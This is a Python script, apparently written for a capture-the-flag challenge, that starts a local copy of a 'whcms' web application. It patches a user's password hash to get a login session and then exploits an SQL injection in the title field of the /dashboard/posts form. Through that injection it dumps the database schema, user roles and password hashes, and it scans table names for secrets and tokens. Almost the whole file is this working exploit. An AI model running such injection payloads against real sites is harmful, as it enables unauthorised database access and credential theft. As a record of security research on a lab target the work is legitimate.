#!/usr/bin/env python3
"""
Verify the genuine whcms-init SQLite schema through the real authenticated
/dashboard/posts SQLi oracle.

The script intentionally uses whcms-init to create the database, patches only the
reader password long enough to obtain a local member session, then restores the
original hash before executing the SQLi reads.  This keeps the DB content dumped
by the oracle representative of a fresh init while avoiding any fabricated
schema.
"""
from __future__ import annotations

import contextlib
import hashlib
import html
import http.cookiejar
import os
import re
import shutil
import signal
import socket
import sqlite3
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import zipfile
from pathlib import Path

ATTEMPT = Path(__file__).resolve().parent
ROOT = ATTEMPT.parents[1]
DIST_ZIP = ROOT / "handout" / "dist.zip"
WORK = ATTEMPT / "work" / "oracle-real-db"
OUT = WORK / "oracle_dump.txt"
MAX_TITLE = 96  # empirically observed route truncation ceiling


def run(cmd: list[str], *, env: dict[str, str] | None = None, timeout: float | None = None, check: bool = True, cwd: Path | None = None) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=str(cwd) if cwd else None, env=env, timeout=timeout, check=check, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


def wait_http(port: int, proc: subprocess.Popen[str], deadline: float = 5.0) -> None:
    end = time.time() + deadline
    last_err: Exception | None = None
    while time.time() < end:
        if proc.poll() is not None:
            raise RuntimeError(f"web exited early with {proc.returncode}")
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=0.25):
                return
        except OSError as e:
            last_err = e
            time.sleep(0.1)
    raise RuntimeError(f"web did not listen on port {port}: {last_err}")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # type: ignore[override]
        return None


def open_no_follow(opener: urllib.request.OpenerDirector, req: urllib.request.Request):
    try:
        return opener.open(req, timeout=5)
    except urllib.error.HTTPError as e:
        # urllib raises on 302 when redirects are disabled; keep the response so
        # Set-Cookie still lands in the CookieJar.
        return e


def setup_real_init() -> tuple[Path, dict[str, str], list[tuple[int, str, str, str]], list[tuple], list[tuple]]:
    if WORK.exists():
        shutil.rmtree(WORK)
    WORK.mkdir(parents=True)
    extract_root = WORK / "dist-extract"
    with zipfile.ZipFile(DIST_ZIP) as zf:
        zf.extractall(extract_root)
    dist = extract_root / "dist"
    for binary in (dist / "bin").glob("whcms-*"):
        binary.chmod(binary.stat().st_mode | 0o111)
    whws = dist / "bin" / "whws"
    if whws.exists():
        whws.chmod(whws.stat().st_mode | 0o111)
    for d in ["data", "config", "logs", "uploads", "run"]:
        (WORK / d).mkdir(exist_ok=True)

    env = os.environ.copy()
    env.update(
        {
            "APP_ROOT": str(dist),
            "DATA_DIR": str(WORK / "data"),
            "CONFIG_DIR": str(WORK / "config"),
            "LOG_DIR": str(WORK / "logs"),
            "UPLOAD_DIR": str(WORK / "uploads"),
            "DB_PATH": str(WORK / "data" / "whcms.sqlite"),
            "PUBLIC_KEY_PATH": str(WORK / "config" / "uov_public.bin"),
            "PRIVATE_KEY_PATH": str(WORK / "run" / "uov_private.json"),
            "SIGNER_SECRET_PATH": str(WORK / "run" / "signer_secret"),
            "SIGNER_URL": "http://127.0.0.1:9",  # not followed by this oracle
            "HTTP_PORT": "0",  # overwritten before web start
            "SIGNER_PORT": "19100",
            "WS_SOCKET_PATH": str(WORK / "run" / "whws.sock"),
        }
    )

    init_log = WORK / "init.stdout"
    init_err = WORK / "init.stderr"
    # whcms-init creates SQLite quickly, then spends a long time generating UOV
    # material/self-testing.  For DB-schema verification we only need the real DB
    # side effect, so kill after the DB has had time to appear.
    with init_log.open("wb") as out, init_err.open("wb") as err:
        subprocess.run(["timeout", "-s", "KILL", "8", str(dist / "bin" / "whcms-init")], env=env, cwd=str(WORK), stdout=out, stderr=err, check=False)

    db_path = Path(env["DB_PATH"])
    if not db_path.exists():
        raise RuntimeError("whcms-init did not create DB_PATH")
    con = sqlite3.connect(db_path)
    try:
        original_users = list(con.execute("SELECT id, username, role, password_hash FROM users ORDER BY id"))
        original_posts = list(con.execute("SELECT id, title, body, public, author, created_at FROM posts ORDER BY id"))
        original_sequence = list(con.execute("SELECT name, seq FROM sqlite_sequence ORDER BY name"))
    finally:
        con.close()
    if not original_users:
        raise RuntimeError("real init DB has no users")

    # The web binary only needs these files to exist for routes we avoid.  The
    # DB oracle itself does not call the signer or public-key route.
    Path(env["SIGNER_SECRET_PATH"]).write_text("dummysecret\n")
    Path(env["PUBLIC_KEY_PATH"]).write_bytes(b"dummy-public-key")
    return dist, env, original_users, original_posts, original_sequence


def patch_reader_for_login_then_restore(db_path: Path, original_users: list[tuple[int, str, str, str]]) -> None:
    con = sqlite3.connect(db_path)
    try:
        con.execute(
            "UPDATE users SET password_hash=? WHERE username='reader'",
            (hashlib.sha256(b"readerpw").hexdigest(),),
        )
        con.commit()
    finally:
        con.close()


def restore_original_users(db_path: Path, original_users: list[tuple[int, str, str, str]]) -> None:
    con = sqlite3.connect(db_path)
    try:
        for uid, username, role, phash in original_users:
            con.execute(
                "UPDATE users SET username=?, role=?, password_hash=? WHERE id=?",
                (username, role, phash, uid),
            )
        con.commit()
    finally:
        con.close()


def article_body(page: str) -> str:
    m = re.search(r"<article[^>]*>.*?<h1>.*?</h1>\s*<p>(.*?)</p>", page, re.S)
    if not m:
        raise RuntimeError("could not find article body in post page")
    return html.unescape(re.sub(r"<.*?>", "", m.group(1))).strip()


def newest_post_id(home: str) -> int:
    ids = [int(x) for x in re.findall(r"/post/(\d+)", home)]
    if not ids:
        raise RuntimeError("home page exposed no post links")
    return max(ids)


def main() -> int:
    dist, env, original_users, original_posts, original_sequence = setup_real_init()
    db_path = Path(env["DB_PATH"])
    patch_reader_for_login_then_restore(db_path, original_users)

    port = free_port()
    env["HTTP_PORT"] = str(port)
    web_log = (WORK / "web.log").open("wb")
    web = subprocess.Popen([str(dist / "bin" / "whcms-web")], cwd=str(WORK), env=env, stdout=web_log, stderr=subprocess.STDOUT)
    try:
        wait_http(port, web)
        jar = http.cookiejar.CookieJar()
        opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar), NoRedirect)
        base = f"http://127.0.0.1:{port}"

        login_url = base + "/login?" + urllib.parse.urlencode({"username": "reader", "password": "readerpw"})
        login = open_no_follow(opener, urllib.request.Request(login_url, method="GET"))
        if getattr(login, "code", None) != 302:
            raise RuntimeError(f"reader login failed; HTTP {getattr(login, 'code', None)}")

        # Preserve the authenticated in-memory session, then restore the DB to
        # the exact original post-init password hashes before using the oracle.
        restore_original_users(db_path, original_users)

        def inject(expr: str) -> str:
            payload = f"x',({expr}),1,'whale',0)--"
            if len(payload) > MAX_TITLE:
                raise ValueError(f"payload too long for title ceiling ({len(payload)} > {MAX_TITLE}): {expr!r}")
            data = urllib.parse.urlencode({"title": payload, "body": "b"}).encode()
            req = urllib.request.Request(base + "/dashboard/posts", data=data, headers={"Content-Type": "application/x-www-form-urlencoded"}, method="POST")
            resp = open_no_follow(opener, req)
            if getattr(resp, "code", None) != 302:
                body = resp.read().decode("utf-8", "replace")[:500]
                raise RuntimeError(f"SQLi POST failed; HTTP {getattr(resp, 'code', None)}; body={body!r}; expr={expr!r}")
            home = urllib.request.urlopen(base + "/", timeout=5).read().decode("utf-8", "replace")
            pid = newest_post_id(home)
            page = urllib.request.urlopen(base + f"/post/{pid}", timeout=5).read().decode("utf-8", "replace")
            return article_body(page)

        queries = [
            # This must be first: every oracle read appends one public post.
            ("posts.summary_initial", "select\ngroup_concat(id||char(58)||title||char(58)||author)\nfrom\nposts"),
            ("names", "select\ngroup_concat(name)\nfrom\nsqlite_master"),
            ("schema.users", "select\nsql\nfrom\nsqlite_master\nwhere\nname='users'"),
            ("schema.posts", "select\nsql\nfrom\nsqlite_master\nwhere\nname='posts'"),
            ("schema.sqlite_sequence", "select\nsql\nfrom\nsqlite_master\nwhere\nname='sqlite_sequence'"),
            ("users.roles", "select\ngroup_concat(username||char(58)||role)\nfrom\nusers"),
            ("users.whale_hash", "select\npassword_hash\nfrom\nusers\nwhere\nusername='whale'"),
            ("users.reader_hash", "select\npassword_hash\nfrom\nusers\nwhere\nusername='reader'"),
            ("sqlite_sequence_after_oracle_writes", "select\ngroup_concat(name||char(58)||seq)\nfrom\nsqlite_sequence"),
        ]

        lines: list[str] = []
        lines.append("# Real whcms-init DB dumped through /dashboard/posts SQLi")
        lines.append(f"workdir: {WORK}")
        lines.append("login: reader hash temporarily patched to sha256('readerpw'), then original hash restored before SQLi reads")
        lines.append(f"title_payload_ceiling: {MAX_TITLE} bytes")
        lines.append("")
        lines.append("## original DB rows from direct sqlite before auth patch")
        lines.append("users:")
        for row in original_users:
            lines.append(repr(row))
        lines.append("posts:")
        for row in original_posts:
            lines.append(repr(row))
        lines.append("sqlite_sequence:")
        for row in original_sequence:
            lines.append(repr(row))
        lines.append("")
        lines.append("## SQLi oracle results")
        results: dict[str, str] = {}
        for label, expr in queries:
            payload_len = len(f"x',({expr}),1,'whale',0)--")
            value = inject(expr)
            results[label] = value
            lines.append(f"[{label}] payload_len={payload_len}")
            lines.append(value)
            lines.append("")

        interesting = re.compile(r"sign|secret|token|sess|auth|config|key|private|public", re.I)
        names = [x.strip() for x in results.get("names", "").split(",") if x.strip()]
        hits = [n for n in names if interesting.search(n)]
        lines.append("## table-name secret/session/token scan")
        lines.append("names=" + repr(names))
        lines.append("interesting_name_hits=" + repr(hits))
        lines.append("conclusion=" + ("DB contains potentially interesting table names" if hits else "DB table names expose no signer secret, token, session, auth, config, or key table"))
        OUT.write_text("\n".join(lines) + "\n")
        print(OUT.read_text())
        return 0
    finally:
        web.terminate()
        try:
            web.wait(timeout=3)
        except subprocess.TimeoutExpired:
            web.kill()
            web.wait(timeout=3)
        web_log.close()


if __name__ == "__main__":
    raise SystemExit(main())
